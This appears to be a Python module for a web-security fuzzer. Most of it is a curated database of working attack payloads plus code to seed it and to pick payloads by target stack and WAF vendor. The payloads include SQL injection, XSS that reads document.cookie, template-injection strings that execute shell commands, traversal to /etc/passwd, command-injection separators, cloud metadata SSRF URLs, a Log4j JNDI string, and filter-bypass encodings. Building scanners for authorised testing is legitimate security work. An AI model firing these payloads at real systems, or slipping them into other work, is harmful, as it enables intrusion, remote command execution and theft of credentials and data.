"""
ProxSynth GitHub Curated Payload Vault & Contextual Database Manager
Persists and indexes high-yield, production-tested security audit vectors from:
- PayloadsAllTheThings (Swisskyrepo)
- SecLists (Daniel Miessler)
- FuzzDB
- PortSwigger Web Security Academy
"""

import logging
from typing import List, Dict, Any, Optional
from sqlalchemy.orm import Session
from backend.database import SessionLocal, FuzzerPayloadEntry
from backend.swissky_payloads import SWISSKY_CURATED_PAYLOADS

logger = logging.getLogger("proxsynth.payload_database")

# ==============================================================================
# CURATED SEED PAYLOADS FROM GITHUB REPOSITORIES
# ==============================================================================

CURATED_GITHUB_SEED_DATA: List[Dict[str, Any]] = [
    # --------------------------------------------------------------------------
    # SQL INJECTION (SQLi) - Sourced from SecLists & PayloadsAllTheThings
    # --------------------------------------------------------------------------
    {
        "source": "SecLists",
        "vuln_category": "SQLI",
        "tech_stack": "ALL",
        "param_context": "NUMERIC",
        "payload": "1 OR 1=1",
        "description": "Classic numeric tautology authentication/record bypass",
        "risk_level": "CRITICAL",
        "tags": "tautology,numeric,generic"
    },
    {
        "source": "SecLists",
        "vuln_category": "SQLI",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "' OR '1'='1",
        "description": "Single-quote string literal tautology bypass",
        "risk_level": "CRITICAL",
        "tags": "tautology,string,generic"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SQLI",
        "tech_stack": "MYSQL",
        "param_context": "STRING",
        "payload": "' UNION SELECT NULL,CONCAT(0x7e,version(),0x7e),NULL-- -",
        "description": "MySQL 3-column Union-based version extraction",
        "risk_level": "CRITICAL",
        "tags": "union-based,mysql,fingerprint"
    },
    {
        "source": "SecLists",
        "vuln_category": "SQLI",
        "tech_stack": "MYSQL",
        "param_context": "NUMERIC",
        "payload": "1 AND SLEEP(5)",
        "description": "MySQL time-based blind sleep delay probe",
        "risk_level": "HIGH",
        "tags": "time-based,blind,mysql"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SQLI",
        "tech_stack": "POSTGRES",
        "param_context": "STRING",
        "payload": "'; SELECT pg_sleep(5)--",
        "description": "PostgreSQL stacked query sleep delay probe",
        "risk_level": "HIGH",
        "tags": "time-based,blind,postgres,stacked"
    },
    {
        "source": "SecLists",
        "vuln_category": "SQLI",
        "tech_stack": "POSTGRES",
        "param_context": "STRING",
        "payload": "' UNION SELECT NULL,version(),NULL--",
        "description": "PostgreSQL Union-based banner extraction",
        "risk_level": "CRITICAL",
        "tags": "union-based,postgres"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SQLI",
        "tech_stack": "SQLITE",
        "param_context": "STRING",
        "payload": "' UNION SELECT sqlite_version(),1,1--",
        "description": "SQLite Union version extraction",
        "risk_level": "CRITICAL",
        "tags": "union-based,sqlite"
    },
    {
        "source": "SecLists",
        "vuln_category": "SQLI",
        "tech_stack": "MSSQL",
        "param_context": "STRING",
        "payload": "'; WAITFOR DELAY '0:0:5'--",
        "description": "Microsoft SQL Server stacked query delay probe",
        "risk_level": "HIGH",
        "tags": "time-based,mssql,stacked"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SQLI",
        "tech_stack": "ORACLE",
        "param_context": "STRING",
        "payload": "' UNION SELECT banner,NULL FROM v$version--",
        "description": "Oracle database version extraction via dual/v$version",
        "risk_level": "CRITICAL",
        "tags": "union-based,oracle"
    },
    {
        "source": "SecLists",
        "vuln_category": "SQLI",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "admin'--",
        "description": "Standard SQL inline single-quote comment truncation",
        "risk_level": "HIGH",
        "tags": "auth-bypass,comment"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SQLI",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "' OR 1=1#",
        "description": "Hash-style SQL comment termination",
        "risk_level": "HIGH",
        "tags": "tautology,mysql,comment"
    },

    # --------------------------------------------------------------------------
    # CROSS-SITE SCRIPTING (XSS) - Sourced from PayloadsAllTheThings & PortSwigger
    # --------------------------------------------------------------------------
    {
        "source": "PortSwigger",
        "vuln_category": "XSS",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "<svg onload=alert(1)>",
        "description": "Inline SVG self-executing onload event handler",
        "risk_level": "HIGH",
        "tags": "svg,event-handler,html5"
    },
    {
        "source": "SecLists",
        "vuln_category": "XSS",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "<img src=x onerror=alert(1)>",
        "description": "Image error event handler XSS breakout",
        "risk_level": "HIGH",
        "tags": "img,event-handler,filter-bypass"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "XSS",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "\"><script>alert(document.domain)</script>",
        "description": "HTML input attribute escape with script tag injection",
        "risk_level": "HIGH",
        "tags": "attribute-escape,script-tag"
    },
    {
        "source": "PortSwigger",
        "vuln_category": "XSS",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "javascript:alert(document.cookie)",
        "description": "URI scheme pseudo-protocol execution in href/src",
        "risk_level": "HIGH",
        "tags": "uri-scheme,href,dom"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "XSS",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "<details open ontoggle=alert(1)>",
        "description": "Details tag auto-firing ontoggle XSS",
        "risk_level": "HIGH",
        "tags": "details,html5,waf-bypass"
    },
    {
        "source": "SecLists",
        "vuln_category": "XSS",
        "tech_stack": "ALL",
        "param_context": "JSON_OBJECT",
        "payload": "</script><script>alert(1)</script>",
        "description": "JSON script context breakout via closing script tag",
        "risk_level": "HIGH",
        "tags": "json-breakout,script-closing"
    },

    # --------------------------------------------------------------------------
    # SERVER-SIDE TEMPLATE INJECTION (SSTI) - Sourced from PayloadsAllTheThings
    # --------------------------------------------------------------------------
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "ALL",
        "param_context": "CODE_TEMPLATE",
        "payload": "{{7*7}}",
        "description": "Polyglot template evaluation probe yielding 49",
        "risk_level": "MEDIUM",
        "tags": "polyglot,detection,probe"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "ALL",
        "param_context": "CODE_TEMPLATE",
        "payload": "${7*7}",
        "description": "Expression language evaluation probe yielding 49",
        "risk_level": "MEDIUM",
        "tags": "el,detection,probe"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "PYTHON",
        "param_context": "CODE_TEMPLATE",
        "payload": "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        "description": "Jinja2 Python os.popen arbitrary command execution",
        "risk_level": "CRITICAL",
        "tags": "jinja2,flask,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "PYTHON",
        "param_context": "CODE_TEMPLATE",
        "payload": "{{''.__class__.__mro__[1].__subclasses__()}}",
        "description": "Python object class hierarchy enumeration via MRO",
        "risk_level": "HIGH",
        "tags": "jinja2,introspection,mro"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "JAVA",
        "param_context": "CODE_TEMPLATE",
        "payload": "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "description": "Spring Framework SpEL expression injection RCE",
        "risk_level": "CRITICAL",
        "tags": "spel,spring,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "JAVA",
        "param_context": "CODE_TEMPLATE",
        "payload": "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
        "description": "FreeMarker Execute utility command execution RCE",
        "risk_level": "CRITICAL",
        "tags": "freemarker,java,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "PHP",
        "param_context": "CODE_TEMPLATE",
        "payload": "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}",
        "description": "Twig PHP registerUndefinedFilterCallback arbitrary code execution",
        "risk_level": "CRITICAL",
        "tags": "twig,php,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "PHP",
        "param_context": "CODE_TEMPLATE",
        "payload": "{php}passthru('id');{/php}",
        "description": "Smarty template engine PHP tag execution",
        "risk_level": "CRITICAL",
        "tags": "smarty,php,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "NODE",
        "param_context": "CODE_TEMPLATE",
        "payload": "#{root.process.mainModule.require('child_process').execSync('id').toString()}",
        "description": "Node Pug template sandbox breakout RCE",
        "risk_level": "CRITICAL",
        "tags": "pug,node,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "NODE",
        "param_context": "CODE_TEMPLATE",
        "payload": "<%= global.process.mainModule.require('child_process').execSync('id').toString() %>",
        "description": "Node EJS template child_process execution RCE",
        "risk_level": "CRITICAL",
        "tags": "ejs,node,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSTI",
        "tech_stack": "RUBY",
        "param_context": "CODE_TEMPLATE",
        "payload": "<%= `id` %>",
        "description": "Ruby ERB template backtick shell execution",
        "risk_level": "CRITICAL",
        "tags": "erb,ruby,rce"
    },

    # --------------------------------------------------------------------------
    # LOCAL FILE INCLUSION (LFI) & PATH TRAVERSAL - Sourced from SecLists & PAT
    # --------------------------------------------------------------------------
    {
        "source": "SecLists",
        "vuln_category": "LFI",
        "tech_stack": "ALL",
        "param_context": "PATH_FILE",
        "payload": "../../../../etc/passwd",
        "description": "Standard Linux /etc/passwd path traversal",
        "risk_level": "CRITICAL",
        "tags": "traversal,linux,disclosure"
    },
    {
        "source": "SecLists",
        "vuln_category": "LFI",
        "tech_stack": "ALL",
        "param_context": "PATH_FILE",
        "payload": "..\\..\\..\\..\\windows\\win.ini",
        "description": "Standard Windows win.ini path traversal",
        "risk_level": "CRITICAL",
        "tags": "traversal,windows,disclosure"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "LFI",
        "tech_stack": "ALL",
        "param_context": "PATH_FILE",
        "payload": "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "description": "URL-encoded slash directory traversal bypass",
        "risk_level": "CRITICAL",
        "tags": "encoded,filter-bypass,linux"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "LFI",
        "tech_stack": "ALL",
        "param_context": "PATH_FILE",
        "payload": "..%252f..%252f..%252fetc%252fpasswd",
        "description": "Double URL-encoded slash directory traversal bypass",
        "risk_level": "CRITICAL",
        "tags": "double-encode,waf-bypass,linux"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "LFI",
        "tech_stack": "PHP",
        "param_context": "PATH_FILE",
        "payload": "php://filter/convert.base64-encode/resource=index.php",
        "description": "PHP stream wrapper base64 filter source code disclosure",
        "risk_level": "CRITICAL",
        "tags": "php-wrapper,base64,source-disclosure"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "LFI",
        "tech_stack": "PHP",
        "param_context": "PATH_FILE",
        "payload": "php://input",
        "description": "PHP input wrapper arbitrary POST payload execution",
        "risk_level": "CRITICAL",
        "tags": "php-wrapper,rce"
    },
    {
        "source": "SecLists",
        "vuln_category": "LFI",
        "tech_stack": "ALL",
        "param_context": "PATH_FILE",
        "payload": "/etc/passwd\x00.jpg",
        "description": "Null byte extension truncation bypass for LFI",
        "risk_level": "HIGH",
        "tags": "null-byte,poison,filter-bypass"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "LFI",
        "tech_stack": "JAVA",
        "param_context": "PATH_FILE",
        "payload": "file:///etc/passwd",
        "description": "Java URLClassLoader / URI file protocol file disclosure",
        "risk_level": "CRITICAL",
        "tags": "java,file-protocol,uri"
    },

    # --------------------------------------------------------------------------
    # COMMAND INJECTION (RCE) - Sourced from FuzzDB & PayloadsAllTheThings
    # --------------------------------------------------------------------------
    {
        "source": "FuzzDB",
        "vuln_category": "RCE",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "; id",
        "description": "Semicolon shell separator executing id command",
        "risk_level": "CRITICAL",
        "tags": "separator,linux,rce"
    },
    {
        "source": "FuzzDB",
        "vuln_category": "RCE",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "| id",
        "description": "Pipe command redirection executing id command",
        "risk_level": "CRITICAL",
        "tags": "pipe,linux,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "RCE",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "$(id)",
        "description": "Subshell command substitution executing id command",
        "risk_level": "CRITICAL",
        "tags": "subshell,linux,rce"
    },
    {
        "source": "FuzzDB",
        "vuln_category": "RCE",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "`id`",
        "description": "Backtick command substitution executing id command",
        "risk_level": "CRITICAL",
        "tags": "backtick,linux,rce"
    },
    {
        "source": "FuzzDB",
        "vuln_category": "RCE",
        "tech_stack": "ASPNET",
        "param_context": "STRING",
        "payload": "& whoami",
        "description": "Windows command chaining executing whoami",
        "risk_level": "CRITICAL",
        "tags": "windows,cmd,whoami"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "RCE",
        "tech_stack": "ALL",
        "param_context": "STRING",
        "payload": "\nid\n",
        "description": "Newline character shell command injection",
        "risk_level": "CRITICAL",
        "tags": "newline,rce"
    },

    # --------------------------------------------------------------------------
    # SERVER-SIDE REQUEST FORGERY (SSRF) - Sourced from PayloadsAllTheThings
    # --------------------------------------------------------------------------
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSRF",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "http://169.254.169.254/latest/meta-data/",
        "description": "AWS EC2 instance metadata extraction service URL",
        "risk_level": "CRITICAL",
        "tags": "aws,metadata,cloud"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSRF",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "http://metadata.google.internal/computeMetadata/v1/",
        "description": "GCP Compute Engine metadata endpoint",
        "risk_level": "CRITICAL",
        "tags": "gcp,metadata,cloud"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSRF",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        "description": "Azure VM instance metadata service endpoint",
        "risk_level": "CRITICAL",
        "tags": "azure,metadata,cloud"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSRF",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "http://127.0.0.1:80",
        "description": "IPv4 standard localhost loopback probe",
        "risk_level": "HIGH",
        "tags": "localhost,loopback"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSRF",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "http://0.0.0.0:80",
        "description": "0.0.0.0 INADDR_ANY localhost bypass probe",
        "risk_level": "HIGH",
        "tags": "filter-bypass,localhost"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSRF",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "http://2130706433/",
        "description": "Decimal integer representation of 127.0.0.1 loopback",
        "risk_level": "HIGH",
        "tags": "decimal-ip,filter-bypass"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "SSRF",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "http://[::]:80/",
        "description": "IPv6 unspecified address loopback probe",
        "risk_level": "HIGH",
        "tags": "ipv6,loopback"
    },

    # --------------------------------------------------------------------------
    # PROTOTYPE POLLUTION - Sourced from PortSwigger Web Security Academy
    # --------------------------------------------------------------------------
    {
        "source": "PortSwigger",
        "vuln_category": "PROTOTYPE_POLLUTION",
        "tech_stack": "NODE",
        "param_context": "JSON_OBJECT",
        "payload": "{\"__proto__\":{\"isAdmin\":true}}",
        "description": "Root Object prototype pollution privilege escalation property",
        "risk_level": "CRITICAL",
        "tags": "proto,node,privilege-escalation"
    },
    {
        "source": "PortSwigger",
        "vuln_category": "PROTOTYPE_POLLUTION",
        "tech_stack": "NODE",
        "param_context": "JSON_OBJECT",
        "payload": "{\"constructor\":{\"prototype\":{\"role\":\"admin\"}}}",
        "description": "Constructor prototype traversal privilege escalation",
        "risk_level": "CRITICAL",
        "tags": "constructor,prototype,node"
    },
    {
        "source": "PortSwigger",
        "vuln_category": "PROTOTYPE_POLLUTION",
        "tech_stack": "NODE",
        "param_context": "STRING",
        "payload": "__proto__[isAdmin]=true",
        "description": "URL query-string bracket notation prototype pollution",
        "risk_level": "HIGH",
        "tags": "qs,prototype,node"
    },

    # --------------------------------------------------------------------------
    # FRAMEWORK-SPECIFIC (Java Spring, PHP Laravel, WordPress, GraphQL)
    # --------------------------------------------------------------------------
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "FRAMEWORK_SPECIFIC",
        "tech_stack": "JAVA",
        "param_context": "PATH_FILE",
        "payload": "/actuator/env",
        "description": "Spring Boot Actuator environment properties endpoint disclosure",
        "risk_level": "HIGH",
        "tags": "spring,actuator,leak"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "FRAMEWORK_SPECIFIC",
        "tech_stack": "JAVA",
        "param_context": "PATH_FILE",
        "payload": "/actuator/heapdump",
        "description": "Spring Boot Actuator memory heapdump extraction endpoint",
        "risk_level": "CRITICAL",
        "tags": "spring,heapdump,sensitive"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "FRAMEWORK_SPECIFIC",
        "tech_stack": "JAVA",
        "param_context": "STRING",
        "payload": "${jndi:ldap://127.0.0.1:1389/a}",
        "description": "Log4j JNDI lookup remote classloader injection",
        "risk_level": "CRITICAL",
        "tags": "log4j,jndi,rce"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "FRAMEWORK_SPECIFIC",
        "tech_stack": "PHP",
        "param_context": "AUTH_HEADER",
        "payload": "0e215962017",
        "description": "PHP Type Juggling magic hash loose comparison bypass",
        "risk_level": "HIGH",
        "tags": "php,type-juggling,magic-hash"
    },
    {
        "source": "SecLists",
        "vuln_category": "FRAMEWORK_SPECIFIC",
        "tech_stack": "WORDPRESS",
        "param_context": "PATH_FILE",
        "payload": "/wp-json/wp/v2/users",
        "description": "WordPress REST API public user enumeration endpoint",
        "risk_level": "MEDIUM",
        "tags": "wordpress,rest-api,recon"
    },
    {
        "source": "SecLists",
        "vuln_category": "FRAMEWORK_SPECIFIC",
        "tech_stack": "WORDPRESS",
        "param_context": "PATH_FILE",
        "payload": "/xmlrpc.php",
        "description": "WordPress XML-RPC system multicall brute-force amplification",
        "risk_level": "MEDIUM",
        "tags": "wordpress,xmlrpc,amplification"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "GRAPHQL",
        "tech_stack": "GRAPHQL",
        "param_context": "CODE_TEMPLATE",
        "payload": "{\"query\":\"{__schema{types{name,fields{name}}}}\"}",
        "description": "GraphQL Full Schema Introspection query extraction",
        "risk_level": "MEDIUM",
        "tags": "graphql,introspection,recon"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "GRAPHQL",
        "tech_stack": "GRAPHQL",
        "param_context": "CODE_TEMPLATE",
        "payload": "{\"query\":\"query { a: __typename b: __typename c: __typename }\"}",
        "description": "GraphQL alias batching / computational amplification probe",
        "risk_level": "MEDIUM",
        "tags": "graphql,batching,amplification"
    },

    # --------------------------------------------------------------------------
    # OPEN REDIRECT - Sourced from SecLists
    # --------------------------------------------------------------------------
    {
        "source": "SecLists",
        "vuln_category": "OPEN_REDIRECT",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "https://example.com",
        "description": "Absolute URL redirect parameter overwrite",
        "risk_level": "MEDIUM",
        "tags": "redirect,absolute"
    },
    {
        "source": "SecLists",
        "vuln_category": "OPEN_REDIRECT",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "//example.com",
        "description": "Protocol-relative scheme redirect bypass",
        "risk_level": "MEDIUM",
        "tags": "redirect,protocol-relative"
    },
    {
        "source": "PayloadsAllTheThings",
        "vuln_category": "OPEN_REDIRECT",
        "tech_stack": "ALL",
        "param_context": "URL_REDIRECT",
        "payload": "/\\example.com",
        "description": "Backslash parser confusion redirect bypass",
        "risk_level": "MEDIUM",
        "tags": "redirect,backslash-bypass"
    }
]

# Incorporate Swissky PayloadsAllTheThings curated vectors into seed vault
CURATED_GITHUB_SEED_DATA.extend(SWISSKY_CURATED_PAYLOADS)


def seed_github_payload_vault(force: bool = False) -> Dict[str, Any]:
    """
    Seeds the SQLite fuzzer_payload_vault database with curated, verified payloads
    from SecLists, PayloadsAllTheThings, FuzzDB, and PortSwigger Web Security Academy.
    """
    db: Session = SessionLocal()
    inserted_count = 0
    skipped_count = 0

    try:
        existing_count = db.query(FuzzerPayloadEntry).count()
        if existing_count >= len(CURATED_GITHUB_SEED_DATA) and not force:
            logger.info(f"Payload vault already fully seeded with {existing_count} vectors.")
            return {
                "status": "already_seeded",
                "total_payloads": existing_count,
                "inserted": 0,
                "skipped": 0
            }

        for item in CURATED_GITHUB_SEED_DATA:
            # Check for existing duplicate by payload and category
            exists = db.query(FuzzerPayloadEntry).filter(
                FuzzerPayloadEntry.payload == item["payload"],
                FuzzerPayloadEntry.vuln_category == item["vuln_category"],
                FuzzerPayloadEntry.tech_stack == item.get("tech_stack", "ALL")
            ).first()

            if exists:
                skipped_count += 1
                continue

            entry = FuzzerPayloadEntry(
                source=item.get("source", "PayloadsAllTheThings"),
                vuln_category=item["vuln_category"],
                tech_stack=item.get("tech_stack", "ALL").upper(),
                param_context=item.get("param_context", "ALL").upper(),
                payload=item["payload"],
                description=item.get("description", ""),
                risk_level=item.get("risk_level", "HIGH"),
                tags=item.get("tags", ""),
                is_active=True,
                success_count=0
            )
            db.add(entry)
            inserted_count += 1

        db.commit()
        total_now = db.query(FuzzerPayloadEntry).count()
        logger.info(f"Payload vault seeding complete: {inserted_count} added, {skipped_count} skipped. Total: {total_now}")
        return {
            "status": "success",
            "inserted": inserted_count,
            "skipped": skipped_count,
            "total_payloads": total_now
        }
    except Exception as ex:
        db.rollback()
        logger.error(f"Error seeding payload vault: {ex}")
        return {
            "status": "error",
            "message": str(ex),
            "inserted": inserted_count,
            "skipped": skipped_count
        }
    finally:
        db.close()


def query_context_payloads(
    tech_stack: Optional[str] = None,
    vuln_category: Optional[str] = None,
    param_context: Optional[str] = None,
    limit: int = 50,
    waf_vendor: Optional[str] = None
) -> List[Dict[str, Any]]:
    """
    Retrieves high-priority curated payloads tailored specifically to the target's
    fingerprinted tech stack, parameter semantic context, and detected WAF vendor.
    Matches exact stack/context/vendor or generic 'ALL' fallback.
    """
    db: Session = SessionLocal()
    try:
        query = db.query(FuzzerPayloadEntry).filter(FuzzerPayloadEntry.is_active == True)

        if vuln_category and vuln_category.strip() and vuln_category.upper() != "ALL":
            query = query.filter(FuzzerPayloadEntry.vuln_category == vuln_category.strip().upper())

        # Tech stack filtering (match specific stack or ALL)
        if tech_stack and tech_stack.strip() and tech_stack.upper() != "ALL":
            stack_norm = tech_stack.strip().upper()
            query = query.filter(
                (FuzzerPayloadEntry.tech_stack == stack_norm) |
                (FuzzerPayloadEntry.tech_stack == "ALL")
            )

        # Parameter context filtering (match specific context or ALL)
        if param_context and param_context.strip() and param_context.upper() != "ALL":
            ctx_norm = param_context.strip().upper()
            query = query.filter(
                (FuzzerPayloadEntry.param_context == ctx_norm) |
                (FuzzerPayloadEntry.param_context == "ALL")
            )

        # WAF vendor filtering (match specific vendor or ALL); vendor-specific vectors sort first
        if waf_vendor and waf_vendor.strip() and waf_vendor.upper() != "ALL":
            vendor_norm = waf_vendor.strip()
            query = query.filter(
                (FuzzerPayloadEntry.waf_vendor == vendor_norm) |
                (FuzzerPayloadEntry.waf_vendor == "ALL")
            )

        # Prioritize tech-stack specific vectors over generic 'ALL'
        results = query.order_by(
            FuzzerPayloadEntry.tech_stack.desc(),
            FuzzerPayloadEntry.success_count.desc(),
            FuzzerPayloadEntry.id.asc()
        ).limit(max(1, min(limit, 200))).all()

        return [entry.to_dict() for entry in results]
    finally:
        db.close()


def import_custom_payload(
    payload: str,
    vuln_category: str,
    tech_stack: str = "ALL",
    param_context: str = "ALL",
    description: str = "",
    risk_level: str = "HIGH",
    source: str = "Custom",
    tags: str = "",
    waf_vendor: str = "ALL"
) -> Dict[str, Any]:
    """Adds a custom verified payload into the persistent SQLite database vault."""
    clean_p = (payload or "").strip()
    if not clean_p:
        return {"status": "error", "message": "Payload string cannot be empty"}

    db: Session = SessionLocal()
    try:
        # Deduplicate identical payloads for the same vuln category / vendor
        existing = db.query(FuzzerPayloadEntry).filter(
            FuzzerPayloadEntry.payload == clean_p,
            FuzzerPayloadEntry.vuln_category == (vuln_category or "CUSTOM").upper().strip(),
            FuzzerPayloadEntry.waf_vendor == (waf_vendor or "ALL")
        ).first()
        if existing:
            existing.success_count = (existing.success_count or 0) + 1
            existing.is_active = True
            if description:
                existing.description = description
            db.commit()
            db.refresh(existing)
            return {"status": "success", "id": existing.id, "entry": existing.to_dict(), "deduplicated": True}

        entry = FuzzerPayloadEntry(
            source=source or "Custom",
            vuln_category=(vuln_category or "CUSTOM").upper().strip(),
            tech_stack=(tech_stack or "ALL").upper().strip(),
            param_context=(param_context or "ALL").upper().strip(),
            payload=clean_p,
            description=description or "User-imported custom test vector",
            risk_level=(risk_level or "HIGH").upper().strip(),
            tags=tags or "custom",
            waf_vendor=(waf_vendor or "ALL"),
            is_active=True,
            success_count=0
        )
        db.add(entry)
        db.commit()
        db.refresh(entry)
        return {
            "status": "success",
            "id": entry.id,
            "entry": entry.to_dict()
        }
    except Exception as ex:
        db.rollback()
        return {"status": "error", "message": str(ex)}
    finally:
        db.close()


def get_payload_vault_stats() -> Dict[str, Any]:
    """Returns real-time distribution statistics of stored fuzzer payloads in SQLite."""
    db: Session = SessionLocal()
    try:
        total = db.query(FuzzerPayloadEntry).count()
        by_category: Dict[str, int] = {}
        for row in db.query(FuzzerPayloadEntry.vuln_category).all():
            cat = row[0]
            by_category[cat] = by_category.get(cat, 0) + 1

        by_stack: Dict[str, int] = {}
        for row in db.query(FuzzerPayloadEntry.tech_stack).all():
            stk = row[0]
            by_stack[stk] = by_stack.get(stk, 0) + 1

        by_source: Dict[str, int] = {}
        for row in db.query(FuzzerPayloadEntry.source).all():
            src = row[0]
            by_source[src] = by_source.get(src, 0) + 1

        return {
            "status": "success",
            "total_payloads": total,
            "categories": by_category,
            "tech_stacks": by_stack,
            "sources": by_source
        }
    finally:
        db.close()
